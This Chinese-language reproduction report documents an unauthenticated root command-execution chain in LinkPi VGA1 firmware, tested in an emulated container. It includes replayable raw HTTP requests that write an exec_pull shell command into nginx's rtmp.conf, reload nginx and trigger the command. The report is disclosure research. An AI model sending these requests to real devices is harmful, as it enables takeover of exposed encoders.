# VULN-relay-rtmpconf-execpull-rce —— LinkPi VGA1 20260930 未认证写 nginx rtmp 配置 → `exec_pull`（relay `conf/updateRtmpConf` + `root/setLphAuth` reload → root 命令执行）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi VGA1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`）
- 组件：`/link/webflex/link/ctx/conf.php` `updateRtmpConf` + `root/setLphAuth`（reload）→ `/usr/nginx/conf/rtmp.conf`
- 根因：
  - 未认证 `relay.php conf/updateRtmpConf` 直接写 `/usr/nginx/conf/rtmp.conf`（内容由请求控制）。
  - `root/setLphAuth` 触发 `nginx -s reload`；rtmp 配置里的 `exec_pull` 指令在 `/flv` 触发 play 时以 root 执行任意命令。
- 触发：未认证 `POST /link/relay.php conf/updateRtmpConf` 写入带 `exec_pull` 的 rtmp 配置（保留 `on_play` 指向 rtmpAuth.php）→ `POST /link/relay.php root/setLphAuth` reload → `GET /flv?port=1935&app=live&stream=x` 触发 exec_pull。
- 可观察现象（实测）：
  - `updateRtmpConf` 返回 `保存成功`；`setLphAuth` 返回 `保存成功`；reload 后等 1.5s 使新 worker 接管。
  - `GET /config/rtmp_7120955f.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-relay-rtmpconf-execpull-rce.pcap`（110 帧，sha256 `bac7315a4a36d23ba9b3095acf95e8254e707b4b54b7c1c7e4640bdb04f49ce7`）、`poc/VULN-relay-rtmpconf-execpull-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：仅 nginx（镜像 `entry.sh` 已起）。不需要额外 daemon/watcher/重启：整条链 3 个未认证 HTTP 请求同步完成。
- 必须保留 `on_play`：nginx-http-flv-module 的 flv_live handler 在 stream 未发布时先查该 application 是否配置了 `on_play` 或 relay pull；都没有则直接退出，不走到 rtmp play，`exec_pull` 不执行。PoC 保留 `on_play http://127.0.0.1/link/rtmpAuth.php;`。
- reload 是异步的：PoC 在 reload 后 sleep 1.5s 再发 `/flv`，新 worker 接管后触发。
- `/flv?...` 的响应不会结束（http-flv 等待流）；PoC 用 3 秒超时发该请求并忽略结果；注入在 exec_pull 时已发生。
- nginx 二进制是 UPX 打包：静态 strings 找不到 `exec_pull` 等指令名；本轮用 `nginx -p /usr/nginx -t` 验证 `exec_pull` 被接受（`syntax is ok`），再以实际 play 触发确认。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-vga1-20260930.zip`（234,660,420 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-vga1-20260930.zip`，
  Last-Modified Thu, 29 Oct 2026 08:32:54 GMT）
  - zip sha256：`e3914a821e56a468ccffafce7da6acae6bda90a7795881543c34b8511fe8b1e3`
  - zip 内：`rootfs.ext4`（462,552,336 字节，**Android sparse v1.0**，sha256 `6e629fff14a456eb4b2c97ef7440843eccfca9c484cf816ec444fd4b009d75f4`）、
    `record.ext4`（104,797,676 字节，**Android sparse v1.0**，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `kernel`（4,645,761 字节，sha256 `ba8ce8d95a5493140a17e140fc34bf342b9d081f869a99717c62ce944c58fb17`）、
    `u-boot.bin`（512,662 字节，sha256 `56b9398bc103b4537cbd4451622614f894e0682ff5ac847945bf483ee309296d`）、
    `config`（959 字节）、`logo.bin/jpg`、`lcd.bin`、`led.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=ss524v100`，`gpio=gpio12_5`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `09453b18c7169bf3a4d70c8c2b642dac8bacc4c2ca03036faade69f9d5c8083f`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 3411 个文件。
    注：`var/run/crond.reboot` 在 ext4 中为 mode 000（root 所有），宿主用户无法 stat/打包（docker build 报
    xattr permission denied），仅对这一份 extracted 副本 `chmod 400` 后构建；其余文件未改。
  - Web 文件核对：`/link/webflex`（499 个文件）、`/usr/nginx/conf`（24 个文件）与 ENC1 / C3531DV200 20260930
    逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/ctx/root.php` sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`。
  - 与 ENC1 / C3531DV200 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）外一致（C3531DV200 里的 3 个 `.swp` 在 VGA1 不存在）；`/link/bin` 24 个文件，
    含 `Monitor`（C3531DV200 无）与 `IT6630`，全部为 ARM32 重新编译；
    BusyBox 为 **v1.31.1**（2022-12-19 05:25:31 PST；ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，C3531DV200 为
    1.30.1，AHD01 为 1.34.1）；PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-vga1:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（ARM32 EABI5，glibc 2.29 armhf，`/lib/ld-linux-armhf.so.3`）；
    ARM32 厂商二进制在本 linux/arm64 容器经 binfmt/qemu 执行，厂商 php-fpm、nginx 及每条报告临时拉起的
    daemon 均显式用 `qemu-arm-static` 运行；`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 厂商 `/etc/profile` 设 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`（rootfs 的 glibc 无 `ld.so.cache`，
    不设则 php-fpm 找不到 `libonig.so.5` 等）；entry.sh 同样 export。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`qemu-arm-static /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `qemu-arm-static /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.31.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200 且带 `<title>LinkPi</title>`；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：ARM32 EABI5（glibc 2.29 armhf），ENC1 为 ARM32 uClibc；C3531DV200 为 aarch64 glibc 2.29。
  2. 机型配置：`group.json` `type`=VGA1；`hardware.json` `fac`/`model`=VGA1、`chip`=SS524V100、
     `function.remote`=true、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio12_5`、
     `mux`=`bspmm 0x10FF0114 0x1001`、`index`=101；`config.json` 35,433 字节。
  3. `/link/bin/Monitor` 存在（`/RPC6`→127.0.0.1:7020），只注册 `remote` 一个对象；JSON-RPC 空指针条目经 `/RPC6`。
  4. BusyBox v1.31.1（与 ENC1V3 相同）→ 影响 `uploadPatch.php` 的 tar 符号链接行为：VGA1 上 tar 拒绝创建
     符号链接（`can't create symlink`）。
  5. 本轮 22 条 VULN 核验结果（20 条从 ENC1 迁移 + 2 条新发现：`VULN-relay-devmode-nginxconf-rce`、`VULN-jsonrpc-null-deref-netmanager-dos`）见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_vga1_20260930 linkpi-vga1:20260930
PORT=$(docker port linkpi_vga1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-rtmpconf-execpull-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-rtmpconf-execpull-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rtmp_7120955f.txt` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /dashboard.php` | 302 |  |
| 65 | `GET /flv?port=1935&app=live&stream=s9fcb937a` | 无响应（超时/挂起） |  |
| 75 | `GET /config/rtmp_7120955f.txt` | 200 | 39 |
| 87 | `GET /config/rtmp_src_1fc7bad6.txt` | 200 | 3150 |
| 103 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-af4de592cc468da4c1c2a5cb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=c1724fbd98557751046daca154856768; path=/
Location: /login.php
```

### 第 2 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateRtmpConf`，把 `exec_pull` 写进 rtmp.conf（含 `; …` 注入）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 311
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-af4de592cc468da4c1c2a5cb
Connection: close

{"url": "conf/updateRtmpConf", "data": "rtmp {\n  server {\n    listen 1935;\n    application live {\n      live on;\n      on_play http://127.0.0.1/link/rtmpAuth.php;\n      exec_pull /bin/sh -c \"id > /link/config/rtmp_7120955f.txt; cat /proc/net/tcp > /link/config/rtmp_src_1fc7bad6.txt\";\n    }\n  }\n}\n"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=984da952526149c8ef6d23190495c8fc; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 3 步：触发 2：`POST /link/relay.php` → `root/setLphAuth` 关掉推流鉴权

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 39
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-af4de592cc468da4c1c2a5cb
Connection: close

{"url": "root/setLphAuth", "data": "0"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=de966e713f7c3aef7c57f39b1e5216a7; path=/

{
    "data": "0",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 4 步：触发 3：`GET /flv?port=1935&app=live&stream=sc<hex>` → nginx-rtmp `exec_pull` 执行注入命令

```http
GET /flv?port=1935&app=live&stream=s9fcb937a HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-af4de592cc468da4c1c2a5cb
Connection: close
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应（/flv 进入播放并保持）；PoC 在 0.08 s 后断开。

### 第 5 步：读回：`GET /config/rtmp_<hex>.txt` → `uid=0(root)`

```http
GET /config/rtmp_7120955f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-af4de592cc468da4c1c2a5cb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 6 步：来源：`GET /config/rtmp_src_<hex>.txt`

```http
GET /config/rtmp_src_1fc7bad6.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-af4de592cc468da4c1c2a5cb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  10: 0B0011AC:0050 0141A8C0:A59A 01 00000000:00000000 00:00000000 00000000     0        0 454314448 1 00000000a62339db 20 4 30 10 -1
  17: 0B0011AC:0050 0141A8C0:A675 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-rtmpconf-execpull-rce.pcap`：**110 帧**；sha256 `bac7315a4a36d23ba9b3095acf95e8254e707b4b54b7c1c7e4640bdb04f49ce7`
- nonce：`RV-af4de592cc468da4c1c2a5cb`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57712`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rtmp_7120955f.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger1: POST /link/relay.php conf/updateRtmpConf writes /usr/nginx/conf/rtmp.conf: HTTP 200 body[:80]='{\n    "data": "",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `trigger2: POST /link/relay.php root/setLphAuth -> nginx -s reload: HTTP 200 body[:80]='{\n    "data": "0",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `verify: GET /config/rtmp_7120955f.txt -> uid=0(root) (nginx-rtmp exec_pull): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.11', 80, '192.168.65.1', 42394), ('172.17.0.11', 80, '192.168.65.1', 42613)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真实设备上 rtmp.conf 被改写后的持久化/重启行为。
- 执行 exec_pull 后的副作用（进程生命周期）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-rtmpconf-execpull-rce.md`
